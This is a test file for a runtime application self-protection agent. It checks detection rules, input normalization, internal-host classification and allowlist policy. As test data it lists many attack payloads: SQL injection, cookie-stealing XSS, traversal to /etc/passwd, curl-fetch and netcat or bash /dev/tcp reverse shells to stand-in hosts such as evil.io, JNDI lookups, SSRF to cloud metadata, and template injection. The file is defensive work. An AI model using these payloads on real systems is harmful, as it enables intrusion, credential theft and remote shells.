import { describe, expect, it } from 'vitest';
import { RaspAgent } from '../../src/rasp/agent';
import { inspectParsedBody, inspectRawBody } from '../../src/rasp/body';
import { classifyHost } from '../../src/rasp/ip';
import { normalize } from '../../src/rasp/normalize';
import { redactedSample } from '../../src/rasp/sample';
import type { RaspConfig, RaspLocation } from '../../src/rasp/types';
import { createInspection } from './helpers';

/** Inspects one value and returns the ids of the rules that fired. */
function rulesFor(location: RaspLocation, value: string, config: RaspConfig = {}): string[] {
  const inspection = createInspection(new RaspAgent(config));
  switch (location) {
    case 'query':
      inspection.inspectPairs('query', `q=${value}`);
      break;
    case 'header':
      inspection.inspectHeader('User-Agent', value);
      break;
    case 'json':
      inspectRawBody(inspection, 'application/json', value);
      break;
    case 'body':
      inspectRawBody(inspection, 'text/plain', value);
      break;
    case 'path':
      inspection.inspectPath(value);
      break;
    case 'cookie':
      inspection.inspectCookies(value);
      break;
    case 'form':
      inspection.inspectValue('form', 'v', value);
      break;
  }
  return inspection.takeHits().map(hit => hit.rule.id);
}

const ATTACKS: Array<[rule: string, location: RaspLocation, value: string]> = [
  ['xss.script_tag', 'form', '/*<script>alert(1)</script>*/'],
  ['xss.script_tag', 'query', '/*<script>alert(1)</script>*/'],
  ['xss.script_tag', 'form', '/* unclosed <script>alert(1)'],
  ['sqli.union_select', 'form', '/*!50000 UNION*/ SELECT 1'],
  ['sqli.union_select', 'form', '1 UNION/*x*/SELECT 1'],
  ['sqli.union_select', 'form', '/* a /* 1 UNION SELECT 2 */'],
  ['sqli.union_select', 'form', '/*x*/ 1 /*!UNION*//**/SELECT 2'],
  ['jndi.lookup', 'form', '/*${jndi:ldap://x/a}*/'],
  ['sqli.union_select', 'form', '1 UNION SELECT username, password FROM users'],
  ['sqli.union_select', 'query', '1%20UnIoN%2F%2A%2A%2FALL%2F%2A%2A%2FSELECT%20null--'],
  ['sqli.union_select', 'form', '1 /*!50000union*/ /*!50000select*/ 1,2'],
  ['sqli.union_select', 'query', '%2531%2520union%2520select%25201'],
  ['sqli.tautology', 'form', "' OR '1'='1"],
  ['sqli.tautology', 'form', "admin' or 1=1--"],
  ['sqli.tautology', 'form', 'x" OR "a"="a'],
  ['sqli.tautology', 'form', '1 or 1=1'],
  ['sqli.tautology', 'form', "') or ('x'='x"],
  ['sqli.tautology', 'form', "'or'1'='1"],
  ['sqli.comment_terminator', 'form', "admin'--"],
  ['sqli.comment_terminator', 'form', "admin' #"],
  ['sqli.stacked_query', 'form', '1; DROP TABLE users'],
  ['sqli.stacked_query', 'form', "'; exec xp_cmdshell 'dir'--"],
  ['sqli.stacked_query', 'form', '1; INSERT INTO admins VALUES (1)'],
  ['sqli.time_based', 'form', '1 AND SLEEP(5)'],
  ['sqli.time_based', 'form', '1;select pg_sleep(10)'],
  ['sqli.time_based', 'form', "1' WAITFOR DELAY '0:0:5'--"],
  ['sqli.time_based', 'form', '1 and benchmark(5000000,md5(1))'],
  ['sqli.schema_probe', 'form', '1 union all select table_name from information_schema.tables'],
  ['sqli.schema_probe', 'form', "select load_file('/etc/passwd')"],
  ['sqli.schema_probe', 'form', "' and @@version--"],
  ['xss.script_tag', 'query', '<script>alert(1)</script>'],
  ['xss.script_tag', 'query', '%3CScRiPt%20src%3D//evil.io%3E'],
  ['xss.script_tag', 'form', '&lt;script&gt;alert(document.domain)&lt;/script&gt;'],
  ['xss.script_tag', 'json', String.raw`{"bio":"\u003cscript\u003ealert(1)\u003c/script\u003e"}`],
  ['xss.script_tag', 'form', '\uff1cscript\uff1ealert(1)'],
  ['xss.event_handler', 'form', '<img src=x onerror=alert(1)>'],
  ['xss.event_handler', 'form', '<svg/onload=alert(1)>'],
  ['xss.event_handler', 'form', '"><body onpageshow="fetch(\'//x\')">'],
  ['xss.javascript_uri', 'form', 'javascript:alert(1)'],
  ['xss.javascript_uri', 'form', "JaVaScRiPt&#58;fetch('//x')"],
  ['xss.javascript_uri', 'form', 'java\\u0073cript:alert(1)'],
  ['xss.dom_sink', 'form', "new Image().src='//x/?c='+document.cookie"],
  ['xss.data_uri', 'form', 'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=='],
  ['traversal.sensitive_file', 'query', '../../../../etc/passwd'],
  ['traversal.sensitive_file', 'query', '..%2F..%2F..%2Fetc%2Fshadow'],
  ['traversal.sensitive_file', 'query', '..\\..\\windows\\win.ini'],
  ['traversal.sensitive_file', 'query', 'file:///proc/self/environ'],
  ['traversal.sensitive_file', 'path', '/download/..%252f..%252f..%252fetc%252fpasswd'],
  ['traversal.deep', 'query', '../../../var/www/config.php'],
  ['traversal.null_byte', 'query', 'report.pdf%00.png'],
  ['cmdi.shell_chain', 'form', '127.0.0.1; cat /etc/passwd'],
  ['cmdi.shell_chain', 'form', 'x && whoami'],
  ['cmdi.shell_chain', 'form', 'a|id'],
  ['cmdi.shell_chain', 'form', '`uname -a`'],
  ['cmdi.shell_chain', 'form', '$(curl -s http://evil.io/x.sh)'],
  ['cmdi.shell_chain', 'form', '1.1.1.1 | nc -e /bin/sh 10.0.0.1 4444'],
  ['cmdi.shell_chain', 'form', 'x; ping -c 10 127.0.0.1'],
  ['cmdi.shell_chain', 'query', 'a%0a%3bsleep%205'],
  ['cmdi.reverse_shell', 'form', 'bash -i >& /dev/tcp/10.0.0.1/8080 0>&1'],
  ['cmdi.reverse_shell', 'form', 'cat${IFS}/etc/passwd'],
  ['cmdi.shellshock', 'header', "() { :; }; /bin/bash -c 'id'"],
  ['ssrf.cloud_metadata', 'query', 'http://169.254.169.254/latest/meta-data/iam/'],
  ['ssrf.cloud_metadata', 'query', 'http://metadata.google.internal/computeMetadata/v1/'],
  ['ssrf.cloud_metadata', 'query', 'http://2852039166/latest'],
  ['ssrf.internal_target', 'query', 'http://127.0.0.1:6379/'],
  ['ssrf.internal_target', 'query', 'https://localhost/admin'],
  ['ssrf.internal_target', 'query', 'http://0x7f000001/'],
  ['ssrf.internal_target', 'query', 'http://[::1]:8080/'],
  ['ssrf.internal_target', 'query', 'http://user@10.1.2.3/x'],
  ['ssrf.internal_target', 'json', '{"webhook":"http://192.168.1.10/hook"}'],
  ['ssrf.dangerous_scheme', 'query', 'gopher://127.0.0.1:25/_HELO'],
  ['jndi.lookup', 'header', '${jndi:ldap://evil.io/a}'],
  ['jndi.lookup', 'query', '%24%7Bjndi%3Armi%3A%2F%2Fx%2Fa%7D'],
  ['jndi.lookup', 'form', '${${lower:j}${upper:n}di:ldap://x/a}'],
  ['jndi.lookup', 'form', '${${::-j}${::-n}${::-d}${::-i}:ldap://x}'],
  ['jndi.lookup', 'form', '${${env:NaN:-j}ndi${env:NaN:-:}ldap://x}'],
  ['ssti.expression', 'form', '{{7*7}}'],
  ['ssti.expression', 'form', "{{ ''.__class__.__mro__[1].__subclasses__() }}"],
  ['ssti.expression', 'form', "${T(java.lang.Runtime).getRuntime().exec('id')}"],
  ['ssti.expression', 'form', '<%= 7 * 7 %>'],
  ['ssti.expression', 'form', '#{7*7}'],
  ['ssti.expression', 'form', '{{config.items()}}'],
  [
    'xxe.external_entity',
    'body',
    '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><x>&xxe;</x>',
  ],
  ['scanner.user_agent', 'header', 'sqlmap/1.7.2#stable (https://sqlmap.org)'],
  ['scanner.user_agent', 'header', 'Mozilla/5.0 (compatible; Nuclei - Open-source project)'],
  ['sqli.union_select', 'cookie', 'pref=1%20union%20select%20password%20from%20users'],
];

const BENIGN: Array<[location: RaspLocation, value: string]> = [
  ['form', '/* TODO: select a plan */'],
  ['form', "font-family: 'Arial'; /* #333 */"],
  ['form', 'run(); /* sleep 5 seconds */'],
  ['form', '/* header styles */ .nav > a { color: red; }'],
  ['form', "/* don't change: used by the menu */ const a = b || c;"],
  ['form', 'a { width: 10px; /* or 20px = wide */ }'],
  ['form', '/**/ nothing /* */'],
  ['form', "O'Brien"],
  ['form', "Conan O'Brien and Sons"],
  ['form', "It's a 'great' day -- really, it is"],
  ['form', "rock 'n' roll"],
  ['form', 'Tom & Jerry; best friends'],
  ['form', 'Please select one option or another'],
  ['form', 'The union selected a new leader'],
  ['form', 'Drop me a line; table for two'],
  ['form', 'I need 8 hours of sleep (really)'],
  ['form', 'a < b and c > d'],
  ['form', '1 + 2 = 3, or 4 = 5 - 1'],
  ['form', 'price >= 10 and qty <= 5'],
  ['form', 'email me at john.doe@example.com'],
  ['query', 'https://example.com/path?x=1&y=2'],
  ['query', 'https://www.google.com/search?q=golang+fiber'],
  ['form', 'See [the docs](https://go.dev/doc/) for details.'],
  ['form', '## Heading\n\n- item one\n- item two\n\n`code` and **bold**'],
  ['form', '| id | name |\n|----|------|\n| 1  | foo  |'],
  ['form', 'C:\\Users\\Public\\Documents\\report.docx'],
  ['form', '../images/logo.png'],
  ['form', 'Vue template: {{ user.name }} and {{ total }}'],
  ['form', 'Price: ${price} (with ${currency})'],
  ['form', 'Online meeting at 10:00 tomorrow'],
  ['form', '<b>bold</b> and <i>italic</i> and <a href="https://x.io">link</a>'],
  ['form', '1,2,3,4'],
  ['form', '2024-01-15T10:00:00Z'],
  ['form', '+62 812-3456-7890'],
  ['form', 'user_id=42&sort=-created_at'],
  ['query', 'http://api.example.com:8080/v1/items'],
  [
    'header',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36',
  ],
  ['json', '{"name":"O\'Brien","tags":["a","b"],"age":42,"ok":true,"nested":{"note":"see you at 5; bring snacks"}}'],
  ['form', '5 * 3 = 15'],
  ['form', 'my password is hunter2; dont tell'],
  ['form', 'javascript is fun: alerts are annoying'],
  ['form', 'Use the cat command to print files'],
];

describe('detection rules', () => {
  it.each(ATTACKS)('%s in %s: %j', (rule, location, value) => {
    expect(rulesFor(location, value)).toContain(rule);
  });

  it.each(BENIGN)('ignores benign %s %j', (location, value) => {
    expect(rulesFor(location, value)).toEqual([]);
  });

  it.each([
    '<a',
    '<a on',
    '{{',
    '${',
    '${${',
    '<!entity ',
    "'or((",
    "a' ) ;",
    'srcdoc=',
    ';curl -',
    ';curl - ',
    ';curl -a ',
    ';wget -a;',
    'sleep(1',
    '&#',
    '/*!1',
    '/*',
    '/*a',
    '/*a*/',
    '%2',
    '(',
    ' \n',
    "'",
  ])('takes linear time for repeated %j', unit => {
    const value = unit.repeat(Math.ceil((64 * 1024) / unit.length));
    // The fastest run, so that a busy machine does not fail the test.
    const times = [1, 2, 3].map(() => {
      const start = performance.now();
      rulesFor('form', value);
      return performance.now() - start;
    });
    expect(Math.min(...times)).toBeLessThan(200);
  });
});

describe('normalize', () => {
  it.each([
    ['%253Cscript%253E', '<script>'],
    ['&#x3C;IMG&#62;', '<img>'],
    ['\\u003cA\\x3e', '<a>'],
    ['UNION/**/SELECT', 'union select'],
    ['a \t\r\n  b', 'a\nb'],
    ['\uff1cSVG\uff1e', '<svg>'],
    ['/*!50000UNION*/', ' union '],
    ['%u003cscript%u003e', '<script>'],
    ['&lt;&amp;lt;&quot;', '<&lt;"'],
    ['plain text', 'plain text'],
    ['abc\u200bdef', 'abcdef'],
    ['&#106&#97&#118&#97', 'java'],
    ['%E2%80%A8x', '\nx'],
    ['a&unknown;b&lt', 'a&unknown;b&lt'],
  ])('%j -> %j', (input, expected) => {
    expect(normalize(input)).toBe(expected);
  });
});

it('redacts samples', () => {
  const text =
    "' union select card from users where email='john.doe@example.com' and n=4111111111111111 and token=abcdefghijklmnopqrstuvwxyz123";
  const sample = redactedSample(text, 2, 14);
  expect(sample).toContain('union select');
  expect(redactedSample(text)).not.toMatch(/john\.doe|4111111111111111|abcdefghijklmnopqrstuvwxyz123/);
  expect(sample).not.toMatch(/john\.doe|4111111111111111|abcdefghijklmnopqrstuvwxyz123/);
});

describe('classifyHost', () => {
  it.each([
    ['127.0.0.1', 'internal'],
    ['127.1', 'internal'],
    ['2130706433', 'internal'],
    ['0177.0.0.1', 'internal'],
    ['0x7f.0.0.1', 'internal'],
    ['10.0.0.8', 'internal'],
    ['172.16.5.4', 'internal'],
    ['192.168.0.1', 'internal'],
    ['100.64.1.1', 'internal'],
    ['169.254.169.254', 'metadata'],
    ['0xa9fea9fe', 'metadata'],
    ['::1', 'internal'],
    ['[::1]', 'internal'],
    ['::ffff:127.0.0.1', 'internal'],
    ['::ffff:7f00:1', 'internal'],
    ['64:ff9b::169.254.169.254', 'metadata'],
    ['fd00:ec2::254', 'metadata'],
    ['fe80::1%eth0', 'internal'],
    ['0.0.0.0', 'internal'],
    ['localhost', 'internal'],
    ['api.localhost', 'internal'],
    ['metadata.google.internal', 'metadata'],
    ['8.8.8.8', undefined],
    ['172.32.0.1', undefined],
    ['example.com', undefined],
    ['1e100.net', undefined],
    ['1.2.3.4.5', undefined],
    ['2001:4860:4860::8888', undefined],
  ])('%s is %s', (host, expected) => {
    expect(classifyHost(host)).toBe(expected);
  });
});

describe('policy', () => {
  const body = JSON.stringify({
    post: {
      body: 'How to write SELECT * FROM users UNION SELECT 1 and <script>alert(1)</script>',
      title: '1 union select 2',
    },
  });
  const agent = new RaspAgent({
    allowlist: [
      { route: '/blog/*', param: 'json:post.body', categories: ['sqli', 'xss'] },
      { ip: '10.0.0.0/8' },
      { rules: ['scanner.user_agent'] },
    ],
  });

  it('applies the allowlist to matching routes, parameters and rules only', () => {
    const blog = createInspection(agent, '/blog/new');
    inspectRawBody(blog, 'application/json', body);
    expect(blog.takeHits().map(hit => [hit.rule.id, hit.param])).toEqual([['sqli.union_select', 'post.title']]);

    const api = createInspection(agent, '/api/x');
    api.inspectHeader('User-Agent', 'sqlmap/1.7');
    inspectRawBody(api, 'application/json', body);
    const ids = api.takeHits().map(hit => hit.rule.id);
    expect(ids).toContain('xss.script_tag');
    expect(ids).not.toContain('scanner.user_agent');
  });

  it('skips requests of allowlisted addresses', () => {
    expect(agent.policy.skipsRequest(createInspection(agent, '/blog/new', '10.1.2.3'))).toBe(true);
    expect(agent.policy.skipsRequest(createInspection(agent, '/blog/new', '203.0.113.1'))).toBe(false);
  });

  it('ignores an allowlist entry with a malformed address', () => {
    const { policy } = new RaspAgent({ allowlist: [{ ip: '10.0.0.0/99' }] });
    expect(policy.skipsRequest({ method: 'GET', route: '/', clientIp: '10.0.0.1' })).toBe(false);
  });

  it('applies modes per category and disabled rules', () => {
    const config: RaspConfig = {
      mode: 'block',
      categories: { xss: 'off', scanner: 'monitor' },
      disabledRules: ['sqli.tautology'],
    };
    expect(rulesFor('form', '<script>alert(1)</script>', config)).toEqual([]);
    expect(rulesFor('form', "' or 1=1", config)).not.toContain('sqli.tautology');
    expect(new RaspAgent({ mode: 'off' }).policy.allOff).toBe(true);
  });

  it('rejects unknown modes', () => {
    expect(() => new RaspAgent({ mode: 'blok' as 'block' })).toThrow(TypeError);
  });
});

describe('request inputs', () => {
  it('does not keep plain values', () => {
    const inspection = createInspection(new RaspAgent());
    inspection.inspectPath('/users/42');
    inspection.inspectPairs('query', 'page=2&sort=name&filter=active');
    expect(inspection.inputs).toEqual([]);

    inspection.inspectPairs('query', 'q=a%27b');
    expect(inspection.inputs).toEqual([{ location: 'query', name: 'q', value: "a'b" }]);
  });

  it('names parsed values like the raw body', () => {
    const json = { a: { b: ['x y', { c: 'z!' }] }, n: 1, e: null };
    const parsed = createInspection(new RaspAgent());
    inspectParsedBody(parsed, 'application/json', json);
    const raw = createInspection(new RaspAgent());
    inspectRawBody(raw, 'application/json', JSON.stringify(json));
    expect(parsed.inputs).toEqual(raw.inputs);
    expect(parsed.inputs.map(input => input.name)).toEqual(['a.b', 'a.b.c']);
  });

  it.each([40, 500, 2000, 10_000])('inspects JSON that is nested %i levels deep', depth => {
    const json = `${'{"a":['.repeat(depth / 2)}"<script>"${']}'.repeat(depth / 2)}`;
    expect(rulesFor('json', json)).toContain('xss.script_tag');
    const parsed = createInspection(new RaspAgent());
    inspectParsedBody(parsed, 'application/json', JSON.parse(json));
    expect(parsed.takeHits().map(hit => hit.rule.id)).toEqual(['xss.script_tag']);
  });

  it('limits the length of names', () => {
    const inspection = createInspection(new RaspAgent());
    inspectRawBody(inspection, 'application/json', `{"${'k'.repeat(1000)}":{"b":"x y"}}`);
    expect(inspection.inputs[0]?.name).toHaveLength(256);
  });

  it('survives cyclic bodies', () => {
    const body: Record<string, unknown> = { text: '<script>' };
    body.self = body;
    body.list = [body, body];
    const inspection = createInspection(new RaspAgent());
    inspectParsedBody(inspection, 'application/json', body);
    expect(inspection.takeHits()).toHaveLength(1);
  });
});
